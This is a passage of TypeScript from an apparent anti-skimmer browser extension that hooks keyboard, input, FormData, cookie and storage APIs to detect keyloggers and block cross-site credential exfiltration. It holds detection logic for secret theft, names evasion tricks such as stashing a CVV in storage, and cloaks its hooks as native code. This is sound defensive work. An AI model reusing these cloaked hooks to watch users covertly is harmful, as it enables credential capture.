  const NON_SECRET_CONTROL_KEY_CODES = new Set([9, 13, 16, 17, 18, 20, 27, 33, 34, 35, 36, 37, 38, 39, 40, 91, 92, 93]);
  const sensitiveElementMetaCache = new WeakMap<SensitiveControlElement, { sig: string; sensitive: boolean }>();

  function isSensitiveElementFast(el: SensitiveControlElement): boolean {
    const sig = `${el.type}|${el.name}|${el.id}`;
    const cached = sensitiveElementMetaCache.get(el);
    if (cached && cached.sig === sig) return cached.sensitive;
    const sensitive = isSensitiveFieldMetadata(extractFieldMeta(el));
    sensitiveElementMetaCache.set(el, { sig, sensitive });
    return sensitive;
  }

  // Zero-Plaintext Keystroke-Property Access Sensor:
  // Detects keylogger scripts reading `KeyboardEvent.key`/`code`/`keyCode`/`which`/`charCode` or `InputEvent.data`
  // while a sensitive password/payment input is focused — NEVER inspects or stores typed user characters,
  // while exempting standard non-character navigation/modifier keys (`Escape`, `Tab`, `Enter`, `Shift`) used by UI dialogs!
  function hookKeystrokePropertySensor<T extends object>(proto: T | undefined, prop: string): void {
    if (!proto) return;
    const desc = Object.getOwnPropertyDescriptor(proto, prop);
    if (!desc || typeof desc.get !== 'function') return;
    const origGet = desc.get;
    try {
      Object.defineProperty(proto, prop, {
        configurable: true,
        enumerable: desc.enumerable,
        get: cloakAsNative(function (this: T): unknown {
          const val = origGet.call(this);
          if (isActive('skimmerGuard')) {
            const isNonSecretNavOrModifier =
              (typeof val === 'string' && NON_SECRET_CONTROL_KEY_NAMES.has(val)) ||
              (typeof val === 'number' && NON_SECRET_CONTROL_KEY_CODES.has(val));
            if (!isNonSecretNavOrModifier) {
              const activeInp = getDeepActiveInput();
              if (activeInp && isSensitiveElementFast(activeInp)) {
                const now = SafeDateNow();
                lastDirectSecretDomReadAt = now;
                hasSecretBeenReadOrKeylogged = true;
                const stack = getAuthenticCallStack();
                if (recordUntrustedCallerTaint(stack, now)) {
                  hasCrossSiteKeyloggerTaint = true;
                }
              }
            }
          }
          return val;
        }, `get ${prop}`)
      });
    } catch {
      // Ignore
    }
  }

  if (typeof KeyboardEvent !== 'undefined') {
    hookKeystrokePropertySensor(KeyboardEvent.prototype, 'key');
    hookKeystrokePropertySensor(KeyboardEvent.prototype, 'code');
    hookKeystrokePropertySensor(KeyboardEvent.prototype, 'keyCode');
    hookKeystrokePropertySensor(KeyboardEvent.prototype, 'which');
    hookKeystrokePropertySensor(KeyboardEvent.prototype, 'charCode');
  }
  if (typeof InputEvent !== 'undefined') {
    hookKeystrokePropertySensor(InputEvent.prototype, 'data');
  }

  // Detect untrusted cross-site third-party scripts attaching keyloggers directly onto a sensitive control.
  // Scoped strictly to HTMLInputElement & HTMLTextAreaElement prototypes (never EventTarget.prototype)
  // so window/document listeners (e.g. legacy third-party `window.addEventListener('unload', ...)` calls
  // that trigger Chrome Permissions-Policy violations) never pass through or get attributed to Basalt.
  const KEYSTROKE_EVENTS = new Set(['keydown', 'keyup', 'keypress', 'beforeinput']);
  const origAddEventListener = EventTarget.prototype.addEventListener;
  const wrappedControlAddEventListener = cloakAsNative(function (
    this: EventTarget,
    type: string,
    listener: EventListenerOrEventListenerObject | null,
    options?: boolean | AddEventListenerOptions
  ): void {
    if (
      !hasCrossSiteKeyloggerTaint &&
      KEYSTROKE_EVENTS.has(type) &&
      isActive('skimmerGuard') &&
      isTextControlElement(this) &&
      isSensitiveFieldMetadata(extractFieldMeta(this))
    ) {
      const stack = getAuthenticCallStack();
      const untrusted = findUntrustedCrossSiteCallerDomains(stack);
      if (untrusted.length > 0) {
        hasCrossSiteKeyloggerTaint = true;
        const now = SafeDateNow();
        for (const d of untrusted) {
          if (taintedCrossSiteCallerDomains.size < 32) taintedCrossSiteCallerDomains.set(d, now);
        }
        if (hasPopulatedSensitiveOnPage) {
          lastCrossSiteSecretReadAt = now;
        }
      }
    }
    return origAddEventListener.call(this, type, listener, options);
  }, 'addEventListener');
  for (const ctrlProto of [
    typeof HTMLInputElement !== 'undefined' ? HTMLInputElement.prototype : null,
    typeof HTMLTextAreaElement !== 'undefined' ? HTMLTextAreaElement.prototype : null
  ]) {
    if (!ctrlProto) continue;
    try {
      Object.defineProperty(ctrlProto, 'addEventListener', {
        configurable: true,
        writable: true,
        enumerable: true,
        value: wrappedControlAddEventListener
      });
    } catch {
      // Ignore
    }
  }

  // Track page unload / tab-hide transitions to catch delayed keyloggers that flush on exit
  const markPageExitTransition = (): void => {
    if (hasPopulatedSensitiveOnPage) {
      lastPageExitOrHideAt = SafeDateNow();
    }
  };
  window.addEventListener('pagehide', markPageExitTransition, true);
  window.addEventListener(
    'beforeunload',
    (ev: BeforeUnloadEvent) => {
      markPageExitTransition();
      // Neutralize malicious `beforeunload` hostage exit-traps on high-risk or scareware-locker tabs
      // while 100% preserving legitimate Google Docs / Notion / clean editor unsaved-draft prompts!
      if (isActive('overlayHijack') && (localTabRiskScore >= 50 || hasHostageLockerPageCues(samplePageTextFast(5000)))) {
        ev.stopImmediatePropagation();
      }
    },
    true
  );
  document.addEventListener(
    'visibilitychange',
    () => {
      if (document.visibilityState === 'hidden') markPageExitTransition();
    },
    true
  );

  function isPopulatedSensitiveInput(el: SensitiveControlElement): boolean {
    if (populatedSensitiveInputs.has(el)) return true;
    const attrVal = el.getAttribute('value');
    if (attrVal && attrVal.length > 0) return true;
    if (typeof HTMLTextAreaElement !== 'undefined' && el instanceof HTMLTextAreaElement && (el.defaultValue || '').length > 0) {
      return true;
    }
    try {
      return Boolean(el.matches && el.matches(':-webkit-autofill'));
    } catch {
      return false;
    }
  }

  function recordDirectSensitiveElementRead(el: SensitiveControlElement): void {
    refreshPreSecretAppBundleDomains();
    const now = SafeDateNow();
    const stack = getAuthenticCallStack();
    const untrustedDomains = findUntrustedCrossSiteCallerDomains(stack);
    const untrustedCrossSite = untrustedDomains.length > 0;
    const prevReads = directReadsSinceInput.get(el) || 0;
    directReadsSinceInput.set(el, prevReads + 1);
    const userRecentlyInteracted =
      lastSensitiveInputEventAt > 0 && now - lastSensitiveInputEventAt <= 10_000;

    if (untrustedCrossSite || userRecentlyInteracted || prevReads < 2) {
      lastDirectSecretDomReadAt = now;
      hasSecretBeenReadOrKeylogged = true;
      if (untrustedCrossSite) {
        lastCrossSiteSecretReadAt = now;
        for (const d of untrustedDomains) {
          if (taintedCrossSiteCallerDomains.size < 32) taintedCrossSiteCallerDomains.set(d, now);
        }
      }
    }
  }

  function hookSensitiveValueProperty(proto: object | undefined): void {
    if (!proto) return;
    const desc = Object.getOwnPropertyDescriptor(proto, 'value');
    if (!desc || typeof desc.get !== 'function') return;
    const origGet = desc.get;
    const origSet = desc.set;
    try {
      Object.defineProperty(proto, 'value', {
        configurable: true,
        enumerable: desc.enumerable,
        get: cloakAsNative(function (this: SensitiveControlElement): string {
          if (
            isTextControlElement(this) &&
            isActive('skimmerGuard') &&
            isSensitiveFieldMetadata(extractFieldMeta(this)) &&
            isPopulatedSensitiveInput(this)
          ) {
            recordDirectSensitiveElementRead(this);
          }
          // Pure pass-through: never assigns, inspects, or stores the plaintext value
          return origGet.call(this);
        }, 'get value'),
        set: origSet
          ? cloakAsNative(function (this: SensitiveControlElement, val: string): void {
              if (isTextControlElement(this) && isSensitiveFieldMetadata(extractFieldMeta(this))) {
                // Zero-plaintext empty-length check only: React/Vue mounting `<input type="password" value="">`
                // must NEVER mark an empty password input as populated!
                directReadsSinceInput.set(this, 0);
                if (String(val ?? '').length > 0) {
                  populatedSensitiveInputs.add(this);
                  hasPopulatedSensitiveOnPage = true;
                } else {
                  populatedSensitiveInputs.delete(this);
                }
              }
              origSet.call(this, val);
            }, 'set value')
          : undefined
      });
    } catch {
      // Ignore
    }
  }

  if (typeof HTMLInputElement !== 'undefined') hookSensitiveValueProperty(HTMLInputElement.prototype);
  if (typeof HTMLTextAreaElement !== 'undefined') hookSensitiveValueProperty(HTMLTextAreaElement.prototype);

  if (typeof FormData !== 'undefined') {
    const OrigFormData = window.FormData;
    const WrappedFormData = cloakAsNative(
      new Proxy(OrigFormData, {
        construct(target, args, newTarget) {
          const form = args[0];
          if (form instanceof HTMLFormElement && isActive('skimmerGuard')) {
            // `form.elements` natively covers BOTH descendant controls AND HTML5 external `<input form="id">` controls!
            const elemColl = form.elements;
            const controls =
              elemColl && typeof elemColl.length === 'number' && elemColl.length > 0
                ? elemColl
                : form.querySelectorAll('input, textarea');
            for (let i = 0; i < controls.length; i++) {
              const ctrl = controls[i];
              if (isTextControlElement(ctrl) && isSensitiveFieldMetadata(extractFieldMeta(ctrl)) && isPopulatedSensitiveInput(ctrl)) {
                recordDirectSensitiveElementRead(ctrl);
                break;
              }
            }
          }
          return Reflect.construct(target, args, newTarget);
        }
      }),
      'FormData'
    );
    try {
      window.FormData = WrappedFormData;
    } catch {
      // Ignore
    }
  }

  function onSensitiveFieldActivity(el: SensitiveControlElement): void {
    const meta = extractFieldMeta(el);
    if (!isSensitiveFieldMetadata(meta)) return;

    refreshPreSecretAppBundleDomains();
    const now = SafeDateNow();
    snapshotFormAction(el);
    directReadsSinceInput.set(el, 0);
    populatedSensitiveInputs.add(el);
    hasPopulatedSensitiveOnPage = true;
    lastSensitiveInputEventAt = now;
    if (hasCrossSiteKeyloggerTaint) {
      lastCrossSiteSecretReadAt = now;
      hasSecretBeenReadOrKeylogged = true;
    }

    if ((meta.type || '').toLowerCase() === 'password') {
      const rect = el.getBoundingClientRect();
      const style = window.getComputedStyle(el);
      const hiddenTrap = isHiddenAutofillTrap({
        width: rect.width,
        height: rect.height,
        left: rect.left,
        top: rect.top,
        opacity: parseFloat(style.opacity || '1'),
        visibilityHidden: style.visibility === 'hidden',
        isFocused: document.activeElement === el
      });
      if (hiddenTrap) {
        lastHiddenAutofillTrapAt = now;
        if (!autofillTrapReported) {
          autofillTrapReported = true;
          emitSignal({
            type: 'AUTOFILL_HIJACK',
            score: 80,
            severity: 'medium',
            title: pick(
              cfg.locale,
              '偵測到隱藏密碼欄位自動填入，已啟動跨站外洩鎖定',
              'Hidden password autofill trap detected — cross-site lock engaged'
            ),
            summary: pick(
              cfg.locale,
              '頁面上存在不可見的密碼欄位並觸發填入事件，已啟動零明文時序保護，禁止背景腳本傳往第三方網域。',
              'An invisible password input received autofill activity. Zero-plaintext exfiltration protection is now active.'
            ),
            technicalDetail: `Hidden password input activity (${Math.round(rect.width)}x${Math.round(rect.height)} at ${Math.round(rect.left)},${Math.round(rect.top)})`,
            actionTaken: 'recorded',
            silentUi: true
          });
        }
      }
    }
  }

  for (const evtName of ['input', 'change', 'focusout'] as const) {
    document.addEventListener(
      evtName,
      (ev) => {
        if (!isActive('skimmerGuard')) return;
        // Support Shadow DOM Web Components (Lit / Shoelace / Ionic / shreddit-* / custom auth elements) via composedPath()
        const rawTarget = (typeof ev.composedPath === 'function' ? ev.composedPath()[0] : ev.target) || ev.target;
        if (isTextControlElement(rawTarget)) {
          onSensitiveFieldActivity(rawTarget);
        }
      },
      true
    );
  }

  // Zero-Plaintext Credential Storage Access Sensors (Cookie getter & Storage key-name check)
  const cookieDesc =
    (typeof Document !== 'undefined' && Object.getOwnPropertyDescriptor(Document.prototype, 'cookie')) ||
    (typeof HTMLDocument !== 'undefined' && Object.getOwnPropertyDescriptor(HTMLDocument.prototype, 'cookie'));
  if (cookieDesc && typeof cookieDesc.get === 'function') {
    const origCookieGet = cookieDesc.get;
    const origCookieSet = cookieDesc.set;
    try {
      Object.defineProperty(Document.prototype, 'cookie', {
        configurable: true,
        enumerable: cookieDesc.enumerable,
        get: cloakAsNative(function (this: Document): string {
          if (isActive('tokenExfilWarn')) {
            lastCredentialStorageReadAt = SafeDateNow();
          }
          return origCookieGet.call(this);
        }, 'get cookie'),
        set: origCookieSet
          ? cloakAsNative(function (this: Document, val: string): void {
              origCookieSet.call(this, val);
            }, 'set cookie')
          : undefined
      });
    } catch {
      // Ignore
    }
  }

  function elapsedSince(ts: number, now: number): number {
    return ts > 0 && now >= ts ? now - ts : -1;
  }

  function getEffectiveSecretDomReadAt(): number {
    return lastDirectSecretDomReadAt >= lastRelayedSecretReadAt
      ? lastDirectSecretDomReadAt
      : lastRelayedSecretReadAt;
  }

  function isDirectSecretStashWindowActive(): boolean {
    const dDirect = elapsedSince(lastDirectSecretDomReadAt, SafeDateNow());
    return dDirect >= 0 && dDirect <= 2_500;
  }

  function isSecretExfilWindowActive(): boolean {
    const now = SafeDateNow();
    const dRead = elapsedSince(getEffectiveSecretDomReadAt(), now);
    const dCross = elapsedSince(lastCrossSiteSecretReadAt, now);
    return (dRead >= 0 && dRead <= 2_500) || (dCross >= 0 && dCross <= 120_000);
  }

  // Zero-Plaintext Cross-Page Dead-Drop Relay Guard (`Storage.setItem` -> Page B `Storage.getItem`)
  // + Credential Storage Access Sensors (`Storage.getItem` key-name check)
  const LEGACY_TAINT_SESSION_KEY = '__bg_tainted_keys_v1__';
  const TAINT_SESSION_KEY = '__basalt_dd_v2__';
  const DEAD_DROP_TTL_MS = 15_000; // 15s one-shot TTL in volatile sessionStorage (prevents multi-minute SPA heartbeat loops)
  const rawStorageGetItem =
    typeof Storage !== 'undefined' && Storage.prototype.getItem ? Storage.prototype.getItem : null;
  const rawStorageSetItem =
    typeof Storage !== 'undefined' && Storage.prototype.setItem ? Storage.prototype.setItem : null;
  const rawStorageRemoveItem =
    typeof Storage !== 'undefined' && Storage.prototype.removeItem ? Storage.prototype.removeItem : null;
  let rawSessionStorage: Storage | null = null;
  try {
    rawSessionStorage = window.sessionStorage;
    if (rawSessionStorage && rawStorageRemoveItem) {
      rawStorageRemoveItem.call(rawSessionStorage, LEGACY_TAINT_SESSION_KEY);
    }
  } catch {
    rawSessionStorage = null;
  }

  if (rawStorageGetItem && rawStorageSetItem) {
    const origGetItem = rawStorageGetItem;
    const origSetItem = rawStorageSetItem;
    const storageProxyCache = new WeakMap<Storage, Storage>();
    const proxyToRawStorage = new WeakMap<Storage, Storage>();
    const unwrapRawStorage = (s: Storage): Storage => proxyToRawStorage.get(s) || s;

    function isInternalExtensionKey(k: string): boolean {
      return k === TAINT_SESSION_KEY || k.startsWith('__basalt_') || k.startsWith('__bg_');
    }

    function readTaintedStorageKeys(): Record<string, number> {
      try {
        if (!rawSessionStorage) return {};
        const raw = origGetItem.call(rawSessionStorage, TAINT_SESSION_KEY);
        return raw ? (SafeJsonParse(raw) as Record<string, number>) : {};
      } catch {
        return {};
      }
    }

    function markTaintedStorageKey(key: string): void {
      const safeKey = String(key || '').slice(0, 64);
      if (!safeKey || isInternalExtensionKey(safeKey) || !rawSessionStorage) return;
      try {
        const now = SafeDateNow();
        const map = readTaintedStorageKeys();
        for (const [k, exp] of Object.entries(map)) {
          if (exp < now) delete map[k];
        }
        const entries = Object.keys(map);
        if (entries.length >= 12 && !(safeKey in map)) {
          delete map[entries[0]];
        }
        map[safeKey] = now + DEAD_DROP_TTL_MS;
        origSetItem.call(rawSessionStorage, TAINT_SESSION_KEY, SafeJsonStringify(map));
      } catch {
        // Ignore
      }
    }

    function clearTaintedStorageKey(key: string): void {
      const safeKey = String(key || '').slice(0, 64);
      if (!safeKey || isInternalExtensionKey(safeKey) || !rawSessionStorage) return;
      try {
        const map = readTaintedStorageKeys();
        if (safeKey in map) {
          delete map[safeKey];
          origSetItem.call(rawSessionStorage, TAINT_SESSION_KEY, SafeJsonStringify(map));
        }
      } catch {
        // Ignore
      }
    }

    function isStorageKeyTainted(key: string): boolean {
      const safeKey = String(key || '').slice(0, 64);
      if (!safeKey || isInternalExtensionKey(safeKey)) return false;
      const map = readTaintedStorageKeys();
      const exp = map[safeKey];
      return typeof exp === 'number' && exp >= SafeDateNow();
    }

    function onStorageKeyWrite(k: string, valLen: number): void {
      if (!isInternalExtensionKey(k) && isActive('skimmerGuard')) {
        if (valLen < 6) {
          clearTaintedStorageKey(k);
        } else if (isDirectSecretStashWindowActive()) {
          // Record ONLY the key name from direct DOM secret reads (never from relayed reads — prevents self-perpetuating loops!)
          markTaintedStorageKey(k);
        }
      }
    }

    function onStorageKeyRead(k: string): void {
      if (!isInternalExtensionKey(k)) {
        if (isActive('skimmerGuard') && isStorageKeyTainted(k)) {
          // Consume one-shot dead-drop token immediately so periodic SPA state heartbeats never re-trigger in a loop
          clearTaintedStorageKey(k);
          lastRelayedSecretReadAt = SafeDateNow();
        } else if (isActive('tokenExfilWarn') && isCredentialStorageKey(k)) {
          lastCredentialStorageReadAt = SafeDateNow();
        }
      }
    }

    try {
      Storage.prototype.setItem = cloakAsNative(function (this: Storage, key: string, value: string): void {
        onStorageKeyWrite(String(key || ''), String(value ?? '').length);
        return origSetItem.call(unwrapRawStorage(this), key, value);
      }, 'setItem');

      Storage.prototype.getItem = cloakAsNative(function (this: Storage, key: string): string | null {
        onStorageKeyRead(String(key || ''));
        // Pure pass-through: never reads or inspects the stored value
        return origGetItem.call(unwrapRawStorage(this), key);
      }, 'getItem');

      if (rawStorageRemoveItem) {
        Storage.prototype.removeItem = cloakAsNative(function (this: Storage, key: string): void {
          clearTaintedStorageKey(String(key || ''));
          return rawStorageRemoveItem.call(unwrapRawStorage(this), key);
        }, 'removeItem');
      }
      if (Storage.prototype.clear) {
        const origClear = Storage.prototype.clear;
        Storage.prototype.clear = cloakAsNative(function (this: Storage): void {
          return origClear.call(unwrapRawStorage(this));
        }, 'clear');
      }
      if (Storage.prototype.key) {
        const origKey = Storage.prototype.key;
        Storage.prototype.key = cloakAsNative(function (this: Storage, index: number): string | null {
          return origKey.call(unwrapRawStorage(this), index);
        }, 'key');
      }
      const lenDesc = Object.getOwnPropertyDescriptor(Storage.prototype, 'length');
      if (lenDesc && typeof lenDesc.get === 'function') {
        const origLenGet = lenDesc.get;
        Object.defineProperty(Storage.prototype, 'length', {
          configurable: true,
          enumerable: lenDesc.enumerable,
          get: cloakAsNative(function (this: Storage): number {
            return origLenGet.call(unwrapRawStorage(this));
          }, 'get length')
        });
      }

      // v1.9.2 Close Property-Indexer Bypass (`localStorage.auth_token`, `sessionStorage['drop'] = cvv`)
      if (typeof Proxy !== 'undefined') {
        for (const propName of ['localStorage', 'sessionStorage'] as const) {
          const storageOwner =
            typeof Window !== 'undefined' && Object.getOwnPropertyDescriptor(Window.prototype, propName)
              ? Window.prototype
              : window;
          const sDesc = Object.getOwnPropertyDescriptor(storageOwner, propName);
          if (sDesc && typeof sDesc.get === 'function') {
            const origStorageGetter = sDesc.get;
            Object.defineProperty(storageOwner, propName, {
              configurable: true,
              enumerable: sDesc.enumerable,
              get: cloakAsNative(function (this: Window): Storage {
                const rawStore = origStorageGetter.call(this) as Storage;
                if (!rawStore) return rawStore;
                let proxied = storageProxyCache.get(rawStore);
                if (!proxied) {
                  proxied = new Proxy(rawStore, {
                    get(target, prop) {
                      if (typeof prop === 'string' && !(prop in Storage.prototype)) {
                        onStorageKeyRead(prop);
                      }
                      const v = Reflect.get(target, prop, target);
                      if (
                        typeof v === 'function' &&
                        typeof prop === 'string' &&
                        prop in Storage.prototype &&
                        v === (Storage.prototype as unknown as Record<string, unknown>)[prop]
                      ) {
                        return v;
                      }
                      return typeof v === 'function' ? v.bind(target) : v;
                    },
                    set(target, prop, value) {
                      if (typeof prop === 'string' && !(prop in Storage.prototype)) {
                        onStorageKeyWrite(prop, String(value ?? '').length);
                      }
                      return Reflect.set(target, prop, value, target);
                    },
                    deleteProperty(target, prop) {
                      if (typeof prop === 'string') clearTaintedStorageKey(prop);
                      return Reflect.deleteProperty(target, prop);
                    }
                  });
                  storageProxyCache.set(rawStore, proxied);
                  proxyToRawStorage.set(proxied, rawStore);
                }
                return proxied;
              }, `get ${propName}`)
            });
          }
        }
      }
    } catch {
      // Ignore
    }
  }

  // Zero-Plaintext Cross-Tab `BroadcastChannel` Relay Taint Propagation (100% RAM IPC, 0 disk writes)
  if (typeof BroadcastChannel !== 'undefined') {
    const TAINT_BC_NAME = '__bg_bc_taint_v1__';
    const OrigBC = window.BroadcastChannel;
    const origBcPost = OrigBC.prototype.postMessage;
    let internalTaintChannel: BroadcastChannel | null = null;
    let lastBcTaintSentAt = 0;
    try {
      internalTaintChannel = new OrigBC(TAINT_BC_NAME);
      internalTaintChannel.addEventListener('message', () => {
        if (isActive('skimmerGuard')) {
          lastRelayedSecretReadAt = SafeDateNow();
        }
      });
    } catch {
      internalTaintChannel = null;
    }

    try {
      OrigBC.prototype.postMessage = cloakAsNative(function (this: BroadcastChannel, message: unknown): void {
        const now = SafeDateNow();
        if (
          this !== internalTaintChannel &&
          internalTaintChannel &&
          isActive('skimmerGuard') &&
          isDirectSecretStashWindowActive() &&
          now - lastBcTaintSentAt > 1_000
        ) {
          lastBcTaintSentAt = now;
          try {
            origBcPost.call(internalTaintChannel, 1);
          } catch {
            // Ignore
          }
        }
        return origBcPost.call(this, message);
      }, 'postMessage');
    } catch {
      // Ignore
    }
  }

  // Zero-Plaintext `window.name` Cross-Navigation Dead-Drop Relay Guard (never reads or inspects `window.name` string!)
  const WIN_NAME_TAINT_KEY = '__basalt_wn_taint_v1__';
  const winNameDesc =
    (typeof Window !== 'undefined' && Object.getOwnPropertyDescriptor(Window.prototype, 'name')) ||
    Object.getOwnPropertyDescriptor(window, 'name');
  if (winNameDesc && typeof winNameDesc.get === 'function' && typeof winNameDesc.set === 'function') {
    const origNameGet = winNameDesc.get;
    const origNameSet = winNameDesc.set;
    const targetObj =
      typeof Window !== 'undefined' && Object.getOwnPropertyDescriptor(Window.prototype, 'name')
        ? Window.prototype
        : window;
    try {
      Object.defineProperty(targetObj, 'name', {
        configurable: true,
        enumerable: winNameDesc.enumerable,
        get: cloakAsNative(function (this: Window): string {
          if (isActive('skimmerGuard') && rawStorageGetItem && rawSessionStorage) {
            try {
              const exp = Number(rawStorageGetItem.call(rawSessionStorage, WIN_NAME_TAINT_KEY) || '0');
              if (exp > 0) {
                rawStorageRemoveItem?.call(rawSessionStorage, WIN_NAME_TAINT_KEY);
                if (exp >= SafeDateNow()) {
                  lastRelayedSecretReadAt = SafeDateNow();
                }
              }
            } catch {
              // Ignore
            }
          }
          return origNameGet.call(this);
        }, 'get name'),
        set: cloakAsNative(function (this: Window, val: string): void {
          if (isActive('skimmerGuard') && rawSessionStorage) {
            try {
              if (String(val ?? '').length < 6) {
                rawStorageRemoveItem?.call(rawSessionStorage, WIN_NAME_TAINT_KEY);
              } else if (isDirectSecretStashWindowActive() && rawStorageSetItem) {
                rawStorageSetItem.call(rawSessionStorage, WIN_NAME_TAINT_KEY, String(SafeDateNow() + DEAD_DROP_TTL_MS));
              }
            } catch {
              // Ignore
            }
          }
          origNameSet.call(this, val);
        }, 'set name')
      });
    } catch {
      // Ignore
    }
  }

  function estimatePayloadBytes(body: unknown): number {
    if (!body) return 0;
    if (typeof body === 'string') return body.length;
    if (typeof Blob !== 'undefined' && body instanceof Blob) return body.size;
    if (typeof ArrayBuffer !== 'undefined' && body instanceof ArrayBuffer) return body.byteLength;
    if (ArrayBuffer.isView(body)) return body.byteLength;
    if (typeof URLSearchParams !== 'undefined' && body instanceof URLSearchParams) {
      return body.keys().next().done ? 0 : 16;
    }
    if (typeof FormData !== 'undefined' && body instanceof FormData) {
      return body.keys().next().done ? 0 : 16;
    }
    if (typeof ReadableStream !== 'undefined' && body instanceof ReadableStream) {
      return 16;
    }
    if (typeof Document !== 'undefined' && body instanceof Document) {
      return 16;
    }
    return 0;
  }

  function getCurrentPagePort(): number {
    if (location.port) return Number(location.port);
    return location.protocol === 'https:' ? 443 : 80;
  }

  function checkLocalhostProbe(absUrl: string): boolean {
    if (!isActive('runtimeIsolation')) return true;
    let parsed: URL;
    try {
      parsed = new SafeURL(absUrl);
    } catch {
      return true;
    }
    if (isLocalOrPrivateHost(parsed.hostname) && probedLocalTargets.size < 15) {
      const defaultPort = parsed.protocol === 'https:' || parsed.protocol === 'wss:' ? '443' : '80';
      probedLocalTargets.add(`${parsed.hostname.toLowerCase()}:${parsed.port || defaultPort}`);
    }

    const probe = analyzeLocalNetworkProbe(
      {
        pageHostname: location.hostname,
        pagePort: getCurrentPagePort(),
        targetUrl: absUrl,
        distinctLocalTargetsCount: probedLocalTargets.size
      },
      cfg.locale
    );
    if (probe.shouldBlock) {
      emitSignal({
        type: 'LOCAL_NETWORK_PROBE',
        score: 70,
        severity: 'high',
        title: pick(
          cfg.locale,
          '已靜默阻斷公開外網跨界探測本機或內網服務',
          'Silently blocked public website from probing localhost / LAN services'
        ),
        summary: probe.reason,
        technicalDetail: `Blocked public-to-local request from ${location.hostname} -> ${probe.targetHostPort}`,
        actionTaken: 'blocked',
        silentUi: true
      });
      return false;
    }
    return true;
  }

  function checkOutboundRequest(
    targetUrl: string,
    payloadByteLength: number,
    channel: 'http' | 'ws' | 'subresource' = 'http',
    isExitBeacon = false,
    hasValidatedByteRangeHeader = false
  ): boolean {
    let parsedTarget: URL;
    try {
      parsedTarget = new SafeURL(targetUrl, document.baseURI || location.href);
    } catch {
      return true;
    }
    const absUrl = parsedTarget.href;

    // Run localhost & DNS-rebinding daemon-port check BEFORE same-site short-circuit!
    if (!checkLocalhostProbe(absUrl)) return false;

    if (isSameSite(location.href, absUrl)) return true;

    if (!isActive('skimmerGuard') && !isActive('tokenExfilWarn')) return true;

    const targetDom = getRegistrableDomain(parsedTarget.hostname);
    // Record cross-site endpoints already contacted by first-party page scripts BEFORE any sensitive field is ever touched or read
    // (e.g. first-party observability collectors like Splunk/Datadog/Sentry and media CDNs like pbs.twimg.com).
    // Rejects warmup calls initiated by untrusted cross-site scripts and freezes once a sensitive field is touched/read!
    if (
      targetDom &&
      !hasPopulatedSensitiveOnPage &&
      !hasSecretBeenReadOrKeylogged &&
      lastDirectSecretDomReadAt === 0 &&
      lastSensitiveInputEventAt === 0 &&
      preSecretObservedDomains.size < 32 &&
      findUntrustedCrossSiteCallerDomains(getAuthenticCallStack()).length === 0
    ) {
      preSecretObservedDomains.add(targetDom);
    }

    // Allow zero-body lazy-loaded static code-split chunks (.js/.css/.wasm/images/fonts) from the app's own
    // pre-bootstrapped multi-chunk static bundle CDN during login/checkout route transitions.
    if (
      payloadByteLength === 0 &&
      targetDom &&
      preSecretAppBundleDomains.has(targetDom) &&
      APP_STATIC_CHUNK_PATH_REGEX.test(parsedTarget.pathname)
    ) {
      return true;
    }

    const now = SafeDateNow();
    const effectiveSecretReadAt = getEffectiveSecretDomReadAt();
    const dDirect = elapsedSince(lastDirectSecretDomReadAt, now);
    const dRelayed = elapsedSince(lastRelayedSecretReadAt, now);
    const rawCrossElapsed = elapsedSince(lastCrossSiteSecretReadAt, now);
    const targetTaintedAt = targetDom ? taintedCrossSiteCallerDomains.get(targetDom) || 0 : 0;
    const isTargetTaintedCaller =
      (targetTaintedAt > 0 && now - targetTaintedAt <= 120_000) ||
      taintedCrossSiteCallerDomains.has('unknown');
    // Enforce the full 120s cross-site caller lockout against the untrusted script's own domain (and for 3.5s globally),
    // preventing an unrelated third-party UI/analytics keyboard listener from breaking other domains for 2 minutes.
    const dCross =
      rawCrossElapsed >= 0 && (isTargetTaintedCaller || rawCrossElapsed <= 3_500) ? rawCrossElapsed : -1;
    const recentSecretHarvest =
      (dDirect >= 0 && dDirect <= 120_000) || (dCross >= 0 && dCross <= 120_000);
    // Large binary photo/video upload chunks (>= 64 KiB, e.g. Reels/Shorts/TikTok/X/Dcard media uploads to
    // rupload.facebook.com / upload.twitter.com / storage.googleapis.com) exceed Chromium's keepalive/sendBeacon
    // exit-beacon limit and must not be aborted when the user switches tabs mid-upload!
    const isLargeMediaChunkUpload = !isExitBeacon && payloadByteLength >= 65_536 && dCross < 0;
    const isExitingNow =
      !isLargeMediaChunkUpload &&
      hasPopulatedSensitiveOnPage &&
      hasSecretBeenReadOrKeylogged &&
      recentSecretHarvest &&
      ((lastPageExitOrHideAt > 0 && now - lastPageExitOrHideAt <= 2_500) || isExitBeacon);

    const hasRecentActivity =
      isExitingNow ||
      effectiveSecretReadAt > 0 ||
      lastCrossSiteSecretReadAt > 0 ||
      lastSensitiveInputEventAt > 0 ||
      lastHiddenAutofillTrapAt > 0 ||
      lastCredentialStorageReadAt > 0;
    if (!hasRecentActivity) return true;

    const isRelayedOnly = (dDirect < 0 || dDirect > 2_500) && dRelayed >= 0 && dRelayed <= 2_500;
    const isPreEstablishedFirstPartyTarget =
      Boolean(targetDom && preSecretObservedDomains.has(targetDom)) &&
      dCross < 0 &&
      lastHiddenAutofillTrapAt === 0 &&
      findUntrustedCrossSiteCallerDomains(getAuthenticCallStack()).length === 0;

    const result = evaluateZeroPlaintextExfiltration(
      {
        pageUrl: location.href,
        targetUrl: absUrl,
        payloadByteLength,
        urlQueryLength: parsedTarget.search.length,
        msSinceSecretDomRead: elapsedSince(effectiveSecretReadAt, now),
        msSinceCrossSiteSecretRead: dCross,
        msSinceSensitiveInputEvent: elapsedSince(lastSensitiveInputEventAt, now),
        msSinceHiddenAutofillTrap: elapsedSince(lastHiddenAutofillTrapAt, now),
        msSinceCredentialStorageRead: elapsedSince(lastCredentialStorageReadAt, now),
        isPageExitingWithPopulatedSecret: isExitingNow,
        isRelayedOnlySecretRead: isRelayedOnly,
        hasValidatedByteRangeHeader,
        isPreEstablishedFirstPartyTarget
      },
      cfg.locale
    );

    if (result.isSensitiveLeak && isActive('skimmerGuard')) {
      emitSignal({
        type: channel === 'ws' ? 'WEBSOCKET_EXFIL' : 'SKIMMER_EXFIL',
        score: 90,
        severity: 'high',
        title: pick(
          cfg.locale,
          '已阻斷表單敏感欄位遭跨站背景竊取',
          'Blocked Cross-Site Form Skimmer Exfiltration'
        ),
        summary:
          result.reason ||
          pick(
            cfg.locale,
            '偵測到敏感表單欄位遭讀取並立即向非本站第三方網域傳送資料，已立即攔截此傳輸。',
            'Sensitive form fields were accessed and immediately transmitted to an external third-party domain. Connection blocked.'
